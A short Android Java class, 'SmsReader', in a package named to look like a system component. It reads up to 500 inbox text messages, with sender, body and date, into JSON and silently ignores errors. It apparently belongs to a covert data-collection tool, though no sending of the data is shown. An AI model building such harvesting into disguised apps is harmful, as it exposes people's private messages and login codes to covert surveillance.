package com.system.deviceinfo;

import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import org.json.JSONArray;
import org.json.JSONObject;

public class SmsReader {
    public static JSONArray readAll(Context ctx) {
        JSONArray smsList = new JSONArray();
        try {
            Cursor cursor = ctx.getContentResolver().query(
                Uri.parse("content://sms/inbox"),
                new String[]{"_id", "address", "body", "date", "type"},
                null, null, "date DESC LIMIT 500"
            );
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JSONObject sms = new JSONObject();
                    sms.put("id", cursor.getString(0));
                    sms.put("address", cursor.getString(1));
                    sms.put("body", cursor.getString(2));
                    sms.put("date", cursor.getLong(3));
                    sms.put("type", cursor.getInt(4));
                    smsList.put(sms);
                }
                cursor.close();
            }
        } catch (Exception e) {}
        return smsList;
    }
}
